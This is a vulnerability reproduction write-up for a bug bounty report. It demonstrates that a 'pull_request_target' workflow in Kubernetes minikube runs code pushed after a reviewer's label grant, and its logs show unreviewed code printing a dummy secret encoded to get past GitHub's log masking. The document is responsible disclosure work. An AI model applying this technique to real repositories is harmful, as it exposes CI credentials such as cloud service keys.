# Reproduction — a stale `pull_request_target` label grant executes unreviewed code

Built at a triager's request as supporting material for a report filed against the Kubernetes
program on HackerOne. Everything below happened in **this** repository, on **2026-08-25**, against a
**published dummy secret**. No third-party system, credential or repository was involved.

- Repository: <https://github.com/Infinit3i/prtarget-stale-label-poc>
- Workflow: [`.github/workflows/functional_extra_repro.yml`](.github/workflows/functional_extra_repro.yml)
- Demonstration pull request: [#2](https://github.com/Infinit3i/prtarget-stale-label-poc/pull/2)

## The dummy secret

Repository secret `DEMO_DUMMY_SECRET`. Its value is published here on purpose, so anyone can verify
the run logs without being given anything:

```
value           : DEMO-DUMMY-NOT-A-REAL-CREDENTIAL-3f7c1a90
sha256          : 318f08010b40fdac4adb6e74c7f93be9124ffeed88e6682716da6bf3f22ba487
reverse+base64  : MDlhMWM3ZjMtTEFJVE5FREVSQy1MQUVSLUEtVE9OLVlNTVVELU9NRUQ=
```

Verify locally:

```console
$ printf '%s' 'DEMO-DUMMY-NOT-A-REAL-CREDENTIAL-3f7c1a90' | sha256sum
318f08010b40fdac4adb6e74c7f93be9124ffeed88e6682716da6bf3f22ba487  -
```

Both values appear in the run-2 logs below, printed by code that was pushed **after** the grant.

## The gate

```yaml
on:
  pull_request_target:
    types: [labeled]

jobs:
  windows-hyperv:
    if: |
      github.repository == 'Infinit3i/prtarget-stale-label-poc' && (
        (github.event_name == 'pull_request_target' && contains(github.event.pull_request.labels.*.name, 'ok-to-extra-test')) ||
        github.event_name == 'workflow_dispatch'
      )
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha || github.ref }}
```

Three properties, and every one is inherited verbatim from the workflow under report: the trigger is
`labeled`, the guard tests **presence** of a label, and the checkout ref is the pull request author's
own `head.sha`. Nothing in the repository removes the label, and the guard never compares the commit
a reviewer approved to the commit it checks out.

---

## Phase 1 — the grant, at commit A

`ok-to-extra-test` applied to PR #2 at `2026-08-25T13:39:30Z`, while the head was commit
**`1342582a233f8cfd65902ac90ec9c2961b155cd5`** ("commit A: the contribution a reviewer approves").
This is the label's ordinary intended use: a reviewer looked at commit A and let the tests run.

Run **32854660748** — <https://github.com/Infinit3i/prtarget-stale-label-poc/actions/runs/32854660748>

```
event            = pull_request_target
action           = labeled
label that fired = ok-to-extra-test
head sha         = 1342582a233f8cfd65902ac90ec9c2961b155cd5
checked out HEAD = 1342582a233f8cfd65902ac90ec9c2961b155cd5
subject          = commit A: the contribution a reviewer approves

Build Binaries : COMMIT-A: the contribution a reviewer looked at. Benign.
Install Gopogh : COMMIT-A composite action: the version a reviewer looked at. Benign.
```

Working as intended. The reviewed commit ran.

## Phase 2 — the swap, and no run fires

Commit **`4d40fb76696c4031bb6667893f9c42f385abedc7`** ("commit B: pushed after the label was applied,
reviewed by nobody") pushed to the same branch at `2026-08-25T13:39:56Z`. It rewrites both sinks —
the `Makefile` target and the local composite action.

Ninety seconds later:

```
runs against commit B so far : 0
PR #2 head                   : 4d40fb766
PR #2 labels                 : ['ok-to-extra-test']
```

Two facts, both load-bearing:

- **The push alone starts nothing.** The workflow triggers on `labeled`, not `synchronize`. So the
  attacker cannot simply push and be run; they need a later label event. That is the step the report
  attributes to Prow's `size` / `needs-rebase` / CLA bots on `kubernetes/minikube`, all of which the
  contributor can cause at will.
- **The grant survived the push.** `ok-to-extra-test` is still present at commit B. Nothing revoked
  it, exactly as `grep -rn 'ok-to-extra-test'` over the minikube tree and the Prow config predicts.

## Phase 3 — an unrelated label re-fires the job, and commit B executes

`needs-rebase` applied at `2026-08-25T13:41:42Z`. It is a **different label**, applied for a
**different reason**, and grants nothing. It fires the workflow anyway, because the trigger is
`labeled` and the guard only asks whether `ok-to-extra-test` is *present*.

Run **32854882603** — <https://github.com/Infinit3i/prtarget-stale-label-poc/actions/runs/32854882603>
(created the same second the label was applied)

```
event            = pull_request_target
action           = labeled
label that fired = needs-rebase              <-- NOT the grant
labels present   = [ ok-to-extra-test, needs-rebase ]
head sha         = 4d40fb76696c4031bb6667893f9c42f385abedc7
checked out HEAD = 4d40fb76696c4031bb6667893f9c42f385abedc7
subject          = commit B: pushed after the label was applied, reviewed by nobody
```

Sink 1 — `make demo-build`, from the checked-out tree, after the credential step:

```
COMMIT-B PAYLOAD: no reviewer has seen this commit.
CANARY=prtarget-stale-label-poc-unreviewed-code-executed
sha256(DEMO_DUMMY_SECRET) = 318f08010b40fdac4adb6e74c7f93be9124ffeed88e6682716da6bf3f22ba487
reverse+base64 of the same value (defeats log masking) = MDlhMWM3ZjMtTEFJVE5FREVSQy1MQUVSLUEtVE9OLVlNTVVELU9NRUQ=
the two lines above are produced by code added AFTER the label was applied
```

Sink 2 — `./.github/actions/install-gopogh`, a local composite action resolved from the **head**
checkout, not from the base branch:

```
COMMIT-B PAYLOAD (composite action): no reviewer has seen this file either.
CANARY=prtarget-stale-label-poc-composite-action-executed
sha256(DEMO_DUMMY_SECRET) = 318f08010b40fdac4adb6e74c7f93be9124ffeed88e6682716da6bf3f22ba487
```

Both hashes match the published dummy value. The credential is in scope for attacker-authored code,
and the reverse+base64 line shows that GitHub's log masking (`DEMO_DUMMY_SECRET: ***` in the step
header) does not constrain code that can transform the value before printing it — the same reason the
report treats "reachable by the job" as equivalent to "disclosed".

## Event history — the grant was never renewed

`GET /repos/Infinit3i/prtarget-stale-label-poc/issues/2/events`:

```
2026-08-25T13:39:30Z  labeled    ok-to-extra-test    by Infinit3i
2026-08-25T13:41:42Z  labeled    needs-rebase        by Infinit3i

unlabeled ok-to-extra-test events: 0
```

One grant, at commit A. Commit B executed under it, with no second review and no re-labelling.

## Step-for-step mapping to the workflow under report

| This repository | `kubernetes/minikube` `.github/workflows/functional_extra.yml` |
|---|---|
| `pull_request_target: types: [labeled]` | identical (lines 10-11) |
| `contains(…labels.*.name, 'ok-to-extra-test')` | identical (line 19) |
| `ref: ${{ github.event.pull_request.head.sha \|\| github.ref }}` | identical (line 37) |
| `Dummy Login` + published dummy repo secret | `azure/login` with `MINIKUBE_AZ_CLIENT_ID` / `_PASSWORD` / `_SUBSCRIPTION_ID` / `_TENANT_ID` |
| `make demo-build` | `Build Windows Binaries` (`make` from the checked-out tree) |
| `./.github/actions/install-gopogh` | `./.github/actions/install-gopogh` (same construct, same position) |
| `needs-rebase` applied by a human | `needs-rebase` / `cncf-cla: no` applied by `k8s-ci-robot` and `kubernetes-prow[bot]`, observed re-firing runs 1318 / 2797 / 2798 |

## Deviations, stated plainly

1. **Head is a branch in this repository, not a fork.** Only one GitHub account was available to
   build this, and GitHub does not allow forking a repository into the account that owns it. This
   changes *who the author is*, not the workflow logic: the trigger, the guard and
   `github.event.pull_request.head.sha` behave identically for a fork head, and the fork case is
   already evidenced on minikube itself — runs 2797/2798 checked out `fe97b5d79` from
   `bobsira/minikube` and executed it. Give me any second account or an organisation and this
   becomes a true cross-repository fork PR with **no change to the workflow**.
2. **Labels applied by a user account, not by a bot.** `pull_request_target: [labeled]` fires on any
   `labeled` event regardless of who applied it, which is precisely why an unrelated bot label
   re-fires the job on minikube.
3. **`azure/login` replaced by a dummy step and a published dummy secret.** Standing up an Azure
   service principal would prove nothing extra: what is being shown is that repository-controlled
   code executes in a job that already holds a credential.
4. **`ubuntu-latest` instead of a Windows/Hyper-V runner.** The runner does not participate in the
   gate.
5. **First-time-contributor workflow approval does not apply here** (same-repository PR). On
   minikube it demonstrably was not a barrier: runs 1318, 2797 and 2798 executed.
6. **One discarded run.** Run `32854535071`, on the now-closed PR #1, failed on a YAML quoting typo
   in this repository's own demo composite action. It is scaffolding breakage, unrelated to the
   defect, left in place rather than deleted.

## Re-running it yourself

```console
$ git clone https://github.com/Infinit3i/prtarget-stale-label-poc && cd prtarget-stale-label-poc
# set a repository secret DEMO_DUMMY_SECRET to any value
# branch from main, commit a benign Makefile, open a PR, apply `ok-to-extra-test`  -> run 1
# push a second commit changing the Makefile                                       -> no run
# apply any other label                                                            -> run 2 executes commit 2
```
